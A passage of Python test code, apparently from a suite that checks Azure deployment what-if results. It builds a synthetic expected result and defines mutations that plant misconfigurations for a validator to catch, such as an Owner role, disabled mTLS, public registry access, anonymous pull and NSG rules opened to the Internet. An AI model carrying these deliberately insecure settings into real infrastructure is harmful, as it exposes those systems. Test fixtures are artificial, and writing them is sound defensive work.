    prefixes = {name: EXPECTED_MAIN_PARAMS[param] for name, param in SUBNET_PREFIX_PARAMS.items()}
    law_ids = {name: prov + "Microsoft.OperationalInsights/workspaces/" + name for name in WORKSPACES}
    nsg_ids = {name: prov + "Microsoft.Network/networkSecurityGroups/" + name for name in EXPECTED_NSG_RULES}
    rt_ids = {name: prov + "Microsoft.Network/routeTables/" + name for name in EXPECTED_ROUTES}
    fw_id = prov + "Microsoft.Network/azureFirewalls/" + FIREWALL_NAME
    policy_id = prov + "Microsoft.Network/firewallPolicies/" + FIREWALL_POLICY
    pip_ids = [prov + f"Microsoft.Network/publicIPAddresses/pip-{FIREWALL_NAME}{sfx}" for sfx in ("", "-mgmt")]
    dns_id = prov + "Microsoft.Network/dnsResolverPolicies/" + DNS_POLICY
    dl_ids = {v[2]: prov + "Microsoft.Network/dnsResolverDomainLists/" + v[2] for v in EXPECTED_DNS_RULES.values()}
    st_id = prov + "Microsoft.Storage/storageAccounts/stfapflowsynthetic"
    nw_rg = _const("networkWatcherResourceGroupName")
    flow_log_id = (f"/subscriptions/{_FAKE_SUB}/resourceGroups/{nw_rg}/providers/Microsoft.Network/networkWatchers/"
                   f"{_network_watcher_name()}/flowLogs/{FLOW_LOG_NAME}")
    vnet_id = prov + "Microsoft.Network/virtualNetworks/vnet-fap-agent-poc"
    env_ids = {name: prov + "Microsoft.App/managedEnvironments/" + name for name in ENVIRONMENTS}
    acr_ids = {role: prov + f"Microsoft.ContainerRegistry/registries/{pfx}synthetic"
               for role, pfx in REGISTRY_NAME_PREFIXES.items()}
    pe_ids = {role: prov + f"Microsoft.Network/privateEndpoints/pe-{pfx}synthetic"
              for role, pfx in REGISTRY_NAME_PREFIXES.items()}
    zone_id = prov + "Microsoft.Network/privateDnsZones/" + PRIVATE_DNS_ZONE
    ids = {n: prov + "Microsoft.ManagedIdentity/userAssignedIdentities/" + n for n in sorted(PULL_IDENTITY_NAMES)}
    push_id = prov + "Microsoft.ManagedIdentity/userAssignedIdentities/" + PUSH_IDENTITY_NAME
    nic_id = prov + f"Microsoft.Network/networkInterfaces/nic-{PUSH_HOST_VM}"
    subst = {"<infra>": prefixes[ACA_SUBNET_NAME], "<sandbox>": prefixes[SANDBOX_SUBNET_NAME],
             "<build>": prefixes[BUILD_SUBNET_NAME],
             "<gateway>": f"{gateway_static_ip}/32" if gateway_static_ip else prefixes[ACA_SUBNET_NAME],
             "<registry-ip>": EXPECTED_ENDPOINT_IPS["registryEndpointIp"],
             "<data-ip>": EXPECTED_ENDPOINT_IPS["registryDataEndpointIp"],
             "<sandbox-registry-ip>": EXPECTED_ENDPOINT_IPS["sandboxRegistryEndpointIp"],
             "<sandbox-data-ip>": EXPECTED_ENDPOINT_IPS["sandboxRegistryDataEndpointIp"]}

    def rules(nsg: str) -> list[dict]:
        return [{"name": name, "properties": {"direction": direction, "description": name,
                                              **dict(zip(RULE_FIELDS, (subst.get(v, v) for v in spec)))}}
                for direction in ("Inbound", "Outbound") for name, spec in EXPECTED_NSG_RULES[nsg][direction].items()]

    def res(rtype: str, rid: str, **extra) -> dict:
        return {"apiVersion": "synthetic", "id": rid, "name": rid.rsplit("/", 1)[-1], "type": rtype,
                "resourceGroup": rg, **extra}

    def subnet(name: str) -> dict:
        if name in FIREWALL_SUBNETS:
            return {"name": name, "properties": {"addressPrefix": prefixes[name]}}
        props = {"addressPrefix": prefixes[name], "networkSecurityGroup": {"id": nsg_ids[SUBNET_NSGS[name]]}}
        if name == BUILD_SUBNET_NAME:
            props["routeTable"] = {"id": rt_ids[SUBNET_ROUTE_TABLES[name]]}
            props["defaultOutboundAccess"] = False
        elif name == PE_SUBNET_NAME:
            props["privateEndpointNetworkPolicies"] = "Enabled"
        else:
            props["delegations"] = [{"name": "Microsoft.App.environments",
                                     "properties": {"serviceName": "Microsoft.App/environments"}}]
            props["routeTable"] = {"id": rt_ids[SUBNET_ROUTE_TABLES[name]]}
        return {"name": name, "properties": props}

    def route_table(name: str) -> dict:
        rsubst = {**subst, "<firewall-ip>": EXPECTED_FIREWALL_PRIVATE_IP}
        routes = []
        for rname, (prefix, hop, ip) in EXPECTED_ROUTES[name].items():
            rp = {"addressPrefix": _subst_value(prefix, rsubst), "nextHopType": hop}
            if ip:
                rp["nextHopIpAddress"] = _subst_value(ip, rsubst)
            routes.append({"name": rname, "properties": rp})
        return res("Microsoft.Network/routeTables", rt_ids[name], location=loc,
                   properties={"disableBgpRoutePropagation": True, "routes": routes})

    def rule_group(gname: str) -> dict:
        priority, colls = EXPECTED_FIREWALL_RULES[gname]
        back = {"<infra>": prefixes[ACA_SUBNET_NAME], "<sandbox>": prefixes[SANDBOX_SUBNET_NAME],
                "<build>": prefixes[BUILD_SUBNET_NAME]}
        return res("Microsoft.Network/firewallPolicies/ruleCollectionGroups", f"{policy_id}/ruleCollectionGroups/{gname}",
                   properties={"priority": priority, "ruleCollections": [
                       {"action": {"type": action}, "name": cname, "priority": cprio,
                        "ruleCollectionType": "FirewallPolicyFilterRuleCollection",
                        "rules": [{"name": rname, "ruleType": "ApplicationRule",
                                   "sourceAddresses": [back.get(x, x) for x in sources],
                                   "protocols": [{"protocolType": t, "port": n} for t, n in protocols],
                                   "targetFqdns": list(fqdns)}
                                  for rname, (sources, protocols, fqdns) in rules.items()]}
                       for cname, (cprio, action, rules) in colls.items()]})

    def domain_list(name: str) -> dict:
        domains = {"dnsdl-fap-allow": [d.replace("<gateway-registry>", acr_ids["gateway"].rsplit("/", 1)[-1])
                                      .replace("<sandbox-registry>", acr_ids["sandbox"].rsplit("/", 1)[-1])
                                      .replace("<location>", loc) for d in EXPECTED_DNS_ALLOWLIST],
                   "dnsdl-fap-block-all": list(DNS_BLOCK_ALL),
                   # Unevaluated before the first deploy, as in the live answer.
                   "dnsdl-fap-gateway": [f"[format('{{0}}.', reference('{env_ids[GATEWAY_ENV]}', '2024-03-01').defaultDomain)]"]}
        return res("Microsoft.Network/dnsResolverDomainLists", dl_ids[name], location=loc,
                   properties={"domains": domains[name]})

    def dns_rule(name: str) -> dict:
        priority, action, list_name = EXPECTED_DNS_RULES[name]
        return res("Microsoft.Network/dnsResolverPolicies/dnsSecurityRules", f"{dns_id}/dnsSecurityRules/{name}",
                   location=loc, properties={"action": {"actionType": action}, "priority": priority,
                                             "dnsResolverDomainLists": [{"id": dl_ids[list_name]}],
                                             "dnsSecurityRuleState": "Enabled"})

    def cap_alert(name: str) -> dict:
        return res("Microsoft.Insights/scheduledQueryRules", prov + f"Microsoft.Insights/scheduledQueryRules/alert-{name}-daily-cap",
                   location=loc, properties={"enabled": True, "scopes": [law_ids[name]], "severity": 2,
                                             "evaluationFrequency": "PT5M", "windowSize": "PT5M",
                                             "criteria": {"allOf": [{"query": CAP_ALERT_QUERY, "operator": "GreaterThan",
                                                                     "threshold": 0, "timeAggregation": "Count"}]}})

    def endpoint(role: str) -> dict:
        ip_var, data_ip_var = REGISTRIES[role][3]
        return res("Microsoft.Network/privateEndpoints", pe_ids[role], location=loc, properties={
            "privateLinkServiceConnections": [{"name": "registry", "properties": {
                "groupIds": ["registry"], "privateLinkServiceId": acr_ids[role]}}],
            "subnet": {"id": f"{vnet_id}/subnets/{PE_SUBNET_NAME}"},
            "ipConfigurations": [
                {"name": "registry", "properties": {"groupId": "registry", "memberName": "registry",
                                                    "privateIPAddress": EXPECTED_ENDPOINT_IPS[ip_var]}},
                {"name": "registry-data", "properties": {
                    "groupId": "registry", "memberName": f"registry_data_{loc}",
                    "privateIPAddress": EXPECTED_ENDPOINT_IPS[data_ip_var]}}]})

    def environment(name: str) -> dict:
        subnet_name, _, infra_rg_suffix = ENVIRONMENTS[name]
        return res("Microsoft.App/managedEnvironments", env_ids[name], location=loc, properties={
            "appLogsConfiguration": {"destination": "azure-monitor"},
            "infrastructureResourceGroup": f"{rg}{infra_rg_suffix}",
            "peerAuthentication": {"mtls": {"enabled": True}},
            "vnetConfiguration": {"infrastructureSubnetId": f"{vnet_id}/subnets/{subnet_name}", "internal": True},
            "workloadProfiles": [{"name": "Consumption", "workloadProfileType": "Consumption"}],
            "zoneRedundant": False})

    target_ids = {**{("Microsoft.App/managedEnvironments", n): env_ids[n] for n in ENVIRONMENTS},
                  ("Microsoft.Network/azureFirewalls", FIREWALL_NAME): fw_id,
                  ("Microsoft.Network/dnsResolverPolicies", DNS_POLICY): dns_id}

    def diagnostics(target: tuple[str, str]) -> dict:
        workspace, categories, destination = DIAG_TARGETS[target]
        props = {"logs": [{"category": c, "enabled": True} for c in categories], "workspaceId": law_ids[workspace]}
        if destination:
            props["logAnalyticsDestinationType"] = destination
        return res("Microsoft.Insights/diagnosticSettings",
                   target_ids[target] + "/providers/Microsoft.Insights/diagnosticSettings/to-log-analytics", properties=props)

    afters = [
        {"apiVersion": "synthetic", "id": rg_id, "name": rg, "type": "Microsoft.Resources/resourceGroups",
         "location": loc},
        *[res("Microsoft.OperationalInsights/workspaces", law_ids[n], location=loc,
              properties={"retentionInDays": 30, "sku": {"name": "PerGB2018"},
                          "workspaceCapping": {"dailyQuotaGb": 1}}) for n in WORKSPACES],
        *[cap_alert(n) for n in WORKSPACES],
        *[route_table(n) for n in EXPECTED_ROUTES],
        res("Microsoft.Network/azureFirewalls", fw_id, location=loc, properties={
            "firewallPolicy": {"id": policy_id}, "sku": {"name": "AZFW_VNet", "tier": "Basic"},
            "ipConfigurations": [{"name": "data", "properties": {
                "publicIPAddress": {"id": pip_ids[0]}, "subnet": {"id": f"{vnet_id}/subnets/{FW_SUBNET_NAME}"}}}],
            "managementIpConfiguration": {"name": "management", "properties": {
                "publicIPAddress": {"id": pip_ids[1]}, "subnet": {"id": f"{vnet_id}/subnets/{FW_MGMT_SUBNET_NAME}"}}}}),
        res("Microsoft.Network/firewallPolicies", policy_id, location=loc,
            properties=copy.deepcopy(EXPECTED_FIREWALL_POLICY_PROPERTIES)),
        *[rule_group(g) for g in EXPECTED_FIREWALL_RULES],
        *[res("Microsoft.Network/publicIPAddresses", pid, location=loc, sku=copy.deepcopy(EXPECTED_PUBLIC_IP[0]),
              properties=copy.deepcopy(EXPECTED_PUBLIC_IP[1])) for pid in pip_ids],
        res("Microsoft.Network/dnsResolverPolicies", dns_id, location=loc),
        *[domain_list(v[2]) for v in EXPECTED_DNS_RULES.values()],
        *[dns_rule(n) for n in EXPECTED_DNS_RULES],
        res("Microsoft.Network/dnsResolverPolicies/virtualNetworkLinks", f"{dns_id}/virtualNetworkLinks/vnet-link",
            location=loc, properties={"virtualNetwork": {"id": vnet_id}}),
        {**res("Microsoft.Network/networkWatchers/flowLogs", flow_log_id, location=loc, properties={
            "enabled": True, "format": {"type": "JSON", "version": 2},
            "retentionPolicy": {"days": FLOW_LOG_RETENTION_DAYS, "enabled": True},
            "storageId": st_id, "targetResourceId": f"{vnet_id}/subnets/{SANDBOX_SUBNET_NAME}"}), "resourceGroup": nw_rg},
        res("Microsoft.Storage/storageAccounts", st_id, location=loc, kind=EXPECTED_STORAGE[0],
            sku=copy.deepcopy(EXPECTED_STORAGE[1]), properties={
                k: ({"bypass": "AzureServices", "defaultAction": "Deny"} if k == "networkAcls" else v)
                for k, v in EXPECTED_STORAGE[2].items()}),
        res("Microsoft.App/jobs", prov + "Microsoft.App/jobs/" + PROBE_JOB, location=loc, properties={
            "configuration": {"manualTriggerConfig": {"parallelism": 1, "replicaCompletionCount": 1},
                              "replicaRetryLimit": 0, "replicaTimeout": 600, "triggerType": "Manual"},
            "environmentId": env_ids[SANDBOX_ENV], "workloadProfileName": "Consumption",
            "template": {"containers": [{"args": ["120"], "command": ["sleep"], "image": PROBE_IMAGE, "name": "probe",
                                         "resources": {"cpu": 0.25, "memory": "0.5Gi"}}]}}),
        *[res("Microsoft.Network/networkSecurityGroups", nsg_ids[n], location=loc, properties={"securityRules": rules(n)})
          for n in EXPECTED_NSG_RULES],
        res("Microsoft.Network/virtualNetworks", vnet_id, location=loc, properties={
            "addressSpace": {"addressPrefixes": [EXPECTED_MAIN_PARAMS["vnetAddressPrefix"]]},
            "subnets": [subnet(n) for n in EXPECTED_SUBNET_NAMES]}),
        *[res("Microsoft.ManagedIdentity/userAssignedIdentities", iid, location=loc) for iid in ids.values()],
        *[res("Microsoft.ContainerRegistry/registries", acr_ids[role], location=loc, sku=dict(EXPECTED_REGISTRY_SKU),
              properties=copy.deepcopy(REGISTRIES[role][2])) for role in REGISTRIES],
        *[endpoint(role) for role in REGISTRIES],
        res("Microsoft.Network/privateDnsZones", zone_id, location="global"),
        res("Microsoft.Network/privateDnsZones/virtualNetworkLinks", zone_id + "/virtualNetworkLinks/vnet-link",
            location="global", properties={"registrationEnabled": False, "virtualNetwork": {"id": vnet_id}}),
        *[res("Microsoft.Network/privateEndpoints/privateDnsZoneGroups", pe_ids[role] + "/privateDnsZoneGroups/default",
              properties={"privateDnsZoneConfigs": [{"name": "privatelink-azurecr-io",
                                                     "properties": {"privateDnsZoneId": zone_id}}]})
          for role in REGISTRIES],
        *[res("Microsoft.Authorization/roleAssignments",
              f"{acr_ids['gateway']}/providers/Microsoft.Authorization/roleAssignments/00000000-0000-0000-0000-00000000000{n}",
              properties={"principalId": f"[reference('{iid}', '2023-01-31').principalId]",
                          "roleDefinitionId": f"/subscriptions/{_FAKE_SUB}/providers/Microsoft.Authorization/"
                                              f"roleDefinitions/{ACR_PULL_ROLE_ID}"})
          for n, iid in enumerate(ids.values())],
        # WI#27: AcrPush for the push identity on each registry, the push identity, the VM and its NIC.
        *[res("Microsoft.Authorization/roleAssignments",
              f"{acr_ids[role]}/providers/Microsoft.Authorization/roleAssignments/00000000-0000-0000-0001-00000000000{n}",
              properties={"principalId": f"[reference('{push_id}', '2023-01-31').principalId]",
                          "roleDefinitionId": f"/subscriptions/{_FAKE_SUB}/providers/Microsoft.Authorization/"
                                              f"roleDefinitions/{ACR_PUSH_ROLE_ID}"})
          for n, role in enumerate(REGISTRIES)],
        res("Microsoft.ManagedIdentity/userAssignedIdentities", push_id, location=loc),
        res("Microsoft.Network/networkInterfaces", nic_id, location=loc, properties={"ipConfigurations": [
            {"name": "ipconfig", "properties": {"privateIPAllocationMethod": "Dynamic",
                                                "subnet": {"id": f"{vnet_id}/subnets/{BUILD_SUBNET_NAME}"}}}]}),
        res("Microsoft.Compute/virtualMachines", prov + f"Microsoft.Compute/virtualMachines/{PUSH_HOST_VM}", location=loc,
            identity={"type": "UserAssigned", "userAssignedIdentities": {push_id: {}}}, properties={
                "hardwareProfile": {"vmSize": PUSH_HOST_SIZE},
                "networkProfile": {"networkInterfaces": [{"id": nic_id, "properties": {"deleteOption": "Delete"}}]},
                # As in the live answer, which masks the SSH key's path and data and the customData.
                "osProfile": {"adminUsername": PUSH_HOST_ADMIN, "allowExtensionOperations": True,
                              "computerName": PUSH_HOST_VM, "customData": WHAT_IF_MASK, "linuxConfiguration": {
                                  "disablePasswordAuthentication": True, "provisionVMAgent": True,
                                  "ssh": {"publicKeys": [{"keyData": "*******", "path": "*******"}]}}},
                "securityProfile": copy.deepcopy(PUSH_HOST_SECURITY),
                "storageProfile": {"diskControllerType": "NVMe", "imageReference": dict(PUSH_HOST_IMAGE),
                                   "osDisk": {"caching": "ReadWrite", "createOption": "FromImage", "deleteOption": "Delete"}}}),
        *[environment(name) for name in ENVIRONMENTS],
        *[diagnostics(target) for target in DIAG_TARGETS],
    ]
    # As in the live answer: what-if lists NetworkWatcherRG (targeted for the flow log) and its
    # Network Watchers as Ignore.
    nw_rg_id = f"/subscriptions/{_FAKE_SUB}/resourceGroups/{nw_rg}"
    ignored = [nw_rg_id] + [f"{nw_rg_id}/providers/Microsoft.Network/networkWatchers/NetworkWatcher_{region}"
                            for region in (loc, "westeurope")]
    return {"status": "Succeeded", "error": None,
            "changes": [{"changeType": "Create", "resourceId": a["id"], "before": None, "after": a} for a in afters]
            + [_unsupported_dns_change(rg_id, symbol) for symbol in GATEWAY_DNS_TYPES]
            + [{"changeType": "Ignore", "resourceId": rid, "before": None, "after": None} for rid in ignored]}


def _after_of(result: dict, rtype: str) -> dict:
    return next(c["after"] for c in result["changes"] if (c.get("after") or {}).get("type") == rtype)


def _after_named(result: dict, rtype: str, prefix: str) -> dict:
    """The `after` of the one `rtype` change whose name starts with `prefix`."""
    (after,) = [c["after"] for c in result["changes"]
                if (c.get("after") or {}).get("type") == rtype and c["after"]["name"].startswith(prefix)]
    return after


def _add_create(result: dict, rtype: str, rid: str) -> None:
    result["changes"].append({"changeType": "Create", "resourceId": rid, "before": None, "after": {
        "id": rid, "type": rtype, "name": rid.rsplit("/", 1)[-1], "location": _const("location")}})


def _rg_id(result: dict) -> str:
    return _after_of(result, "Microsoft.Resources/resourceGroups")["id"]


def _wi_extra_public_ip(r):
    _add_create(r, "Microsoft.Network/publicIPAddresses",
                _rg_id(r) + "/providers/Microsoft.Network/publicIPAddresses/pip-sneaky")


def _wi_delete(r):
    nsg = next(c for c in r["changes"] if (c.get("after") or {}).get("type") == "Microsoft.Network/networkSecurityGroups")
    r["changes"].append({**copy.deepcopy(nsg), "changeType": "Delete", "before": nsg["after"], "after": None})


def _wi_unsupported(r):
    r["changes"][1]["changeType"] = "Unsupported"


def _wi_outside_rg(r):
    _add_create(r, "Microsoft.ManagedIdentity/userAssignedIdentities",
                f"/subscriptions/{_FAKE_SUB}/resourceGroups/rg-other/providers/"
                "Microsoft.ManagedIdentity/userAssignedIdentities/id-fap-gateway")


def _wi_modify_without_after(r):
    r["changes"].append({"changeType": "Modify", "resourceId": _rg_id(r) + "/providers/x/y/z",
                         "before": None, "after": None})


def _wi_owner_role(r):
    ra = _after_of(r, "Microsoft.Authorization/roleAssignments")["properties"]
    ra["roleDefinitionId"] = ra["roleDefinitionId"].replace(ACR_PULL_ROLE_ID, "8e3af657-a8ff-443c-a75c-2fe8c4bcb635")


def _wi_nsg(r, name: str = GATEWAY_NSG) -> dict[str, dict]:
    """{rule name: rule} of the named NSG."""
    nsg = _after_named(r, "Microsoft.Network/networkSecurityGroups", name)
    return {rule["name"]: rule for rule in nsg["properties"]["securityRules"]}


def _wi_nsg_widened(r):
    _wi_nsg(r)["AllowPlatformAzureMonitorOutbound"]["properties"]["destinationAddressPrefix"] = "Internet"


def _wi_diag_storage_sink(r):
    _after_of(r, "Microsoft.Insights/diagnosticSettings")["properties"]["storageAccountId"] = (
        f"/subscriptions/{_FAKE_SUB}/resourceGroups/x/providers/Microsoft.Storage/storageAccounts/z")


def _wi_diag_console_disabled(r):
    _after_of(r, "Microsoft.Insights/diagnosticSettings")["properties"]["logs"][0]["enabled"] = False


def _wi_env(r, name: str = GATEWAY_ENV) -> dict:
    return _after_named(r, "Microsoft.App/managedEnvironments", name)["properties"]


def _wi_mtls_off(r):
    _wi_env(r)["peerAuthentication"]["mtls"]["enabled"] = False


def _wi_zone_redundant(r):
    _wi_env(r)["zoneRedundant"] = True


def _wi_dedicated_profile(r):
    _wi_env(r)["workloadProfiles"].append({"name": "big", "workloadProfileType": "D32"})


def _wi_log_analytics_destination(r):
    _wi_env(r)["appLogsConfiguration"] = {"destination": "log-analytics",
                                          "logAnalyticsConfiguration": {"customerId": "x"}}


def _wi_registry(r, role: str = "gateway") -> dict:
    return _after_named(r, "Microsoft.ContainerRegistry/registries", REGISTRY_NAME_PREFIXES[role])


def _wi_acr(r, role: str = "gateway") -> dict:
    return _wi_registry(r, role)["properties"]


def _wi_acr_admin_user(r):
    _wi_acr(r)["adminUserEnabled"] = True


def _wi_acr_sku(r):
    _wi_registry(r)["sku"] = {"name": "Basic"}


def _wi_acr_public_access(r):
    _wi_acr(r)["publicNetworkAccess"] = "Enabled"


def _wi_acr_public_access_unset(r):
    del _wi_acr(r)["publicNetworkAccess"]


def _wi_acr_bypass(r):
    _wi_acr(r)["networkRuleBypassOptions"] = "AzureServices"


def _wi_acr_anonymous_pull(r):
    _wi_acr(r)["anonymousPullEnabled"] = True


def _wi_drop_type(r, rtype: str) -> None:
    r["changes"] = [c for c in r["changes"] if (c.get("after") or {}).get("type") != rtype]


def _wi_pe_removed(r):
    _wi_drop_type(r, "Microsoft.Network/privateEndpoints")
    _wi_drop_type(r, "Microsoft.Network/privateEndpoints/privateDnsZoneGroups")


def _wi_pe(r, role: str = "gateway") -> dict:
    return _after_named(r, "Microsoft.Network/privateEndpoints", "pe-" + REGISTRY_NAME_PREFIXES[role])["properties"]


def _wi_pe_other_target(r):
    _wi_pe(r)["privateLinkServiceConnections"][0]["properties"]["privateLinkServiceId"] = (
        f"/subscriptions/{_FAKE_SUB}/resourceGroups/rg-other/providers/Microsoft.ContainerRegistry/registries/acrother")


def _wi_pe_other_group(r):
    _wi_pe(r)["privateLinkServiceConnections"][0]["properties"]["groupIds"] = ["registry_data_westeurope"]


def _wi_pe_manual_connection(r):
    _wi_pe(r)["manualPrivateLinkServiceConnections"] = copy.deepcopy(_wi_pe(r)["privateLinkServiceConnections"])


def _wi_pe_in_aca_subnet(r):
    _wi_pe(r)["subnet"]["id"] = _wi_pe(r)["subnet"]["id"].replace(PE_SUBNET_NAME, ACA_SUBNET_NAME)


def _wi_acr_link(r) -> dict:
    """The privatelink.azurecr.io zone's VNet link."""
    (link,) = [c["after"] for c in r["changes"]
               if (c.get("after") or {}).get("type") == "Microsoft.Network/privateDnsZones/virtualNetworkLinks"
               and f"/privateDnsZones/{PRIVATE_DNS_ZONE}/" in c["after"]["id"]]
    return link


def _wi_dns_unlinked(r):
    r["changes"] = [c for c in r["changes"] if (c.get("after") or {}) is not _wi_acr_link(r)]


def _wi_dns_other_vnet(r):
    _wi_acr_link(r)["properties"]["virtualNetwork"]["id"] = (
        f"/subscriptions/{_FAKE_SUB}/resourceGroups/rg-other/providers/Microsoft.Network/virtualNetworks/vnet-other")


def _wi_dns_registration(r):
    _wi_acr_link(r)["properties"]["registrationEnabled"] = True


def _wi_dns_zone_group_other_zone(r):
    group = _after_of(r, "Microsoft.Network/privateEndpoints/privateDnsZoneGroups")["properties"]
    group["privateDnsZoneConfigs"][0]["properties"]["privateDnsZoneId"] = (
        f"/subscriptions/{_FAKE_SUB}/resourceGroups/rg-other/providers/Microsoft.Network/privateDnsZones/{PRIVATE_DNS_ZONE}")


def _wi_dns_zone_regional(r):
    _after_named(r, "Microsoft.Network/privateDnsZones", PRIVATE_DNS_ZONE)["location"] = _const("location")


def _wi_pe_global(r):
    _after_of(r, "Microsoft.Network/privateEndpoints")["location"] = "global"


def _wi_nsg_add_outbound(r, name: str, destination: str, priority: int, nsg: str = GATEWAY_NSG) -> None:
    source = EXPECTED_MAIN_PARAMS["sandboxSubnetPrefix" if nsg == SANDBOX_NSG else "infraSubnetPrefix"]
    _after_named(r, "Microsoft.Network/networkSecurityGroups", nsg)["properties"]["securityRules"].append(
        {"name": name, "properties": {"direction": "Outbound", "access": "Allow", "priority": priority,
                                      "protocol": "Tcp", "sourceAddressPrefix": source,
                                      "sourcePortRange": "*", "destinationAddressPrefix": destination,
                                      "destinationPortRange": "443"}})


def _wi_vnet_subnets(r) -> dict[str, dict]:
    return {s["name"]: s for s in _after_of(r, "Microsoft.Network/virtualNetworks")["properties"]["subnets"]}


def _wi_pe_rule_to(r, destination: str) -> None:
    _wi_nsg(r)["AllowAcrRegistryEndpointOutbound"]["properties"]["destinationAddressPrefix"] = destination


def _wi_acr_export_enabled(r):
    _wi_acr(r)["policies"]["exportPolicy"]["status"] = "enabled"


def _wi_pe_ip_outside_subnet(r):
    _wi_pe(r)["ipConfigurations"][0]["properties"]["privateIPAddress"] = "10.40.0.4"


def _wi_pe_extra_ip_config(r):
    _wi_pe(r)["ipConfigurations"].append({"name": "extra", "properties": {
        "groupId": "registry", "memberName": "registry_data_westeurope", "privateIPAddress": "10.40.1.8"}})


def _wi_pe_ip_configs_removed(r):
    del _wi_pe(r)["ipConfigurations"]


def _wi_pe_subnet_nsg_detached(r):
    del _wi_vnet_subnets(r)[PE_SUBNET_NAME]["properties"]["networkSecurityGroup"]


def _wi_pe_subnet_policies(r):
    _wi_vnet_subnets(r)[PE_SUBNET_NAME]["properties"]["privateEndpointNetworkPolicies"] = "Disabled"


def _wi_extra_subnet(r):
    _after_of(r, "Microsoft.Network/virtualNetworks")["properties"]["subnets"].append(
        {"name": "snet-other", "properties": {"addressPrefix": "10.40.5.0/27"}})


def _wi_env_on_pe_subnet(r):
    cfg = _wi_env(r)["vnetConfiguration"]
    cfg["infrastructureSubnetId"] = cfg["infrastructureSubnetId"].replace(ACA_SUBNET_NAME, PE_SUBNET_NAME)


def _wi_law_local_auth(r):
    # The live what-if omits `features`; a deployed read-back carries it.
    _after_of(r, "Microsoft.OperationalInsights/workspaces")["properties"]["features"] = {"disableLocalAuth": False}


def _wi_system_assigned_identity(r):
    _after_of(r, "Microsoft.App/managedEnvironments")["identity"] = {"type": "SystemAssigned"}


def _wi_foreign_subnet(r):
    _wi_env(r)["vnetConfiguration"]["infrastructureSubnetId"] = (
        f"/subscriptions/{_FAKE_SUB}/resourceGroups/rg-other/providers/Microsoft.Network/virtualNetworks/"
        "vnet-other/subnets/snet-open")


def _wi_shared_infrastructure_rg(r):
    _wi_env(r)["infrastructureResourceGroup"] = "rg-shared-platform"


def _wi_law_sku_read_back(r):
    # A deployed read-back carries extra SKU fields; only the name is compared.
    sku = _after_of(r, "Microsoft.OperationalInsights/workspaces")["properties"]["sku"]
    sku.update(name="Standalone", lastSkuUpdate="2026-01-01T00:00:00Z")


# ---- WI#24: sandbox environment, per-subnet NSGs, sandbox registry, gateway DNS


def _wi_sandbox_env_on_gateway_subnet(r):
    cfg = _wi_env(r, SANDBOX_ENV)["vnetConfiguration"]
    cfg["infrastructureSubnetId"] = cfg["infrastructureSubnetId"].replace(SANDBOX_SUBNET_NAME, ACA_SUBNET_NAME)


def _wi_sandbox_env_shares_infra_rg(r):
    _wi_env(r, SANDBOX_ENV)["infrastructureResourceGroup"] = _wi_env(r)["infrastructureResourceGroup"]


def _wi_sandbox_env_mtls_off(r):
    _wi_env(r, SANDBOX_ENV)["peerAuthentication"]["mtls"]["enabled"] = False


def _wi_sandbox_subnet_on_nsg(nsg: str):
    def mutate(r):
        ref = _wi_vnet_subnets(r)[SANDBOX_SUBNET_NAME]["properties"]["networkSecurityGroup"]
        ref["id"] = ref["id"].rsplit("/", 1)[0] + "/" + nsg
    return mutate


def _wi_sandbox_rule_to(rule: str, destination: str):
    def mutate(r):
        _wi_nsg(r, SANDBOX_NSG)[rule]["properties"]["destinationAddressPrefix"] = destination
    return mutate


def _wi_gateway_inbound_from(source: str):
    def mutate(r):
        _wi_nsg(r)["AllowSandboxToGatewayInbound"]["properties"]["sourceAddressPrefix"] = source
    return mutate


def _wi_sandbox_dns_any_port(r):
    _wi_nsg(r, SANDBOX_NSG)["AllowSandboxAzureDnsOutbound"]["properties"]["destinationPortRange"] = "*"


def _wi_pe_nsg_allows_outbound(r):
    _after_named(r, "Microsoft.Network/networkSecurityGroups", PE_NSG)["properties"]["securityRules"].append(
        {"name": "AllowEndpointOutbound", "properties": {
            "direction": "Outbound", "access": "Allow", "priority": 100, "protocol": "*",
            "sourceAddressPrefix": EXPECTED_MAIN_PARAMS["privateEndpointSubnetPrefix"], "sourcePortRange": "*",
            "destinationAddressPrefix": "*", "destinationPortRange": "*"}})


def _wi_sandbox_acr_anonymous_pull_off(r):
    _wi_acr(r, "sandbox")["anonymousPullEnabled"] = False


def _wi_sandbox_acr_public_access(r):
    _wi_acr(r, "sandbox")["publicNetworkAccess"] = "Enabled"


def _wi_sandbox_acr_admin_user(r):
    _wi_acr(r, "sandbox")["adminUserEnabled"] = True


def _wi_acrpull_on_sandbox_registry(r):
    gateway, sandbox = _wi_registry(r)["id"], _wi_registry(r, "sandbox")["id"]
    for c in r["changes"]:
        if (c.get("after") or {}).get("type") == "Microsoft.Authorization/roleAssignments":
            c["after"]["id"] = c["after"]["id"].replace(gateway, sandbox)
            c["resourceId"] = c["after"]["id"]


def _wi_sandbox_pe_on_gateway_ips(r):
    configs = _wi_pe(r, "sandbox")["ipConfigurations"]
    configs[0]["properties"]["privateIPAddress"] = EXPECTED_ENDPOINT_IPS["registryEndpointIp"]
    configs[1]["properties"]["privateIPAddress"] = EXPECTED_ENDPOINT_IPS["registryDataEndpointIp"]


def _wi_sandbox_pe_targets_gateway_registry(r):
    _wi_pe(r, "sandbox")["privateLinkServiceConnections"][0]["properties"]["privateLinkServiceId"] = (
        _wi_registry(r)["id"])


def _wi_sandbox_pe_in_sandbox_subnet(r):
    pe = _wi_pe(r, "sandbox")
    pe["subnet"]["id"] = pe["subnet"]["id"].replace(PE_SUBNET_NAME, SANDBOX_SUBNET_NAME)


def _wi_sandbox_diag_missing(r):
    sandbox = _after_named(r, "Microsoft.App/managedEnvironments", SANDBOX_ENV)["id"]
    r["changes"] = [c for c in r["changes"] if not (
        (c.get("after") or {}).get("type") == "Microsoft.Insights/diagnosticSettings" and c["after"]["id"].startswith(sandbox))]


def _wi_unsupported_on_deployed_env(r):
    for c in r["changes"]:
        if (c.get("after") or {}).get("type") == "Microsoft.App/managedEnvironments" and c["after"]["name"] == GATEWAY_ENV:
            c["changeType"] = "NoChange"
    r["changes"].append(_unsupported_dns_change(_rg_id(r), "zone"))


def _wi_unsupported_from_sandbox_env(r):
    r["changes"] = [c for c in r["changes"] if c["changeType"] != "Unsupported"]
    r["changes"].append(_unsupported_dns_change(_rg_id(r), "zone", env=SANDBOX_ENV))


def _wi_unsupported_other_module(r):
    change = _unsupported_dns_change(_rg_id(r), "zone")
    change["unsupportedReason"] = change["unsupportedReason"].replace(".gatewayDns.", ".network.")
    r["changes"].append(change)


def _wi_unsupported_dns_in_other_rg(r):
    r["changes"] = [c for c in r["changes"] if c["changeType"] != "Unsupported"]
